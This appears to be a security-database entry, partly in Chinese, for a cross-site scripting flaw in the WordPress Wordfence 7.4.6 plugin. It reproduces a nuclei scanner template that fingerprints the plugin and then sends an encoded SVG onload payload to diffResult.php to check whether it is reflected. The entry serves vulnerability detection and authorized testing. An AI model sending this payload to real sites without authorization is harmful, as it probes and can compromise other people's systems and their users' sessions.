---
title: 'wordpress-wordfence-xss: WordPress Wordfence 7.4.6 - Cross0Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: wordpress-wordfense
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wordpress-wordfence-xss.yaml
biupoc_url: https://poc.biu.life/ti/celzbF3ZKHG9pTbHeNwvFh0dx8NBaTbLdqE4s3n2EJggS9FExV8NDVTr60O6GNr9kJieCB4IbvI0PYFKbo8BVw8XYOqvAh15Ku00JSsRRKMhc_fjSJg
references:
- https://docs.escape.tech/documentation/reference/vulnerabilities/wordpress_wordfence_xss/
- https://github.com/ping-0day/templates/blob/main/wordpress-wordfence-xss.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/1296
- https://patchstack.com/database/wordpress/plugin/wordfence/vulnerability/wordpress-wordfence-security-firewall-malware-scan-plugin-7-6-0-authenticated-stored-cross-site-scripting-xss-vulnerability
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-wordfence-security-firewall-malware-scan-cross-site-scripting-7-6-0
---

# wordpress-wordfence-xss: WordPress Wordfence 7.4.6 - Cross0Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/celzbF3ZKHG9pTbHeNwvFh0dx8NBaTbLdqE4s3n2EJggS9FExV8NDVTr60O6GNr9kJieCB4IbvI0PYFKbo8BVw8XYOqvAh15Ku00JSsRRKMhc_fjSJg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：wordpress-wordfense
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Wordfence 7.4.6 is vulnerable to cross-site scripting.

## PoC

```yaml
id: wordpress-wordfence-xss

info:
  name: WordPress Wordfence 7.4.6 - Cross0Site Scripting
  author: madrobot
  severity: medium
  description: WordPress Wordfence 7.4.6 is vulnerable to cross-site scripting.
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 5.4
    cwe-id: CWE-80
  metadata:
    max-request: 2
  tags: wordpress,wp-plugin,xss,wordfence,vuln

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET /wp-content/plugins/wordfence/readme.txt HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: word
        internal: true
        words:
          - 'Wordfence Security - '

  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/wordfence/lib/diffResult.php?file=%27%3E%22%3Csvg%2Fonload=confirm%28%27test%27%29%3E"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "'>\"<svg/onload=confirm('test')>"
        part: body

      - type: word
        words:
          - "text/html"
        part: header

      - type: status
        status:
          - 200
# digest: 4b0a004830460221009f002400059c07135d5fb01044c7b5afe0f52c7161e701212a2184d86650b35f022100ba1862ad3cb8c34ac842a4f31ce84f477ba7163d62b672de799b4e76c59f6603:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wordpress-wordfence-xss-wordpress-wordfence-7-4-6-cross0site-scripting.yaml`](../../pocs/2025/2025_wordpress-wordfence-xss-wordpress-wordfence-7-4-6-cross0site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wordpress-wordfence-xss.yaml
- https://docs.escape.tech/documentation/reference/vulnerabilities/wordpress_wordfence_xss/
- https://github.com/ping-0day/templates/blob/main/wordpress-wordfence-xss.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/1296
- https://patchstack.com/database/wordpress/plugin/wordfence/vulnerability/wordpress-wordfence-security-firewall-malware-scan-plugin-7-6-0-authenticated-stored-cross-site-scripting-xss-vulnerability
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-wordfence-security-firewall-malware-scan-cross-site-scripting-7-6-0
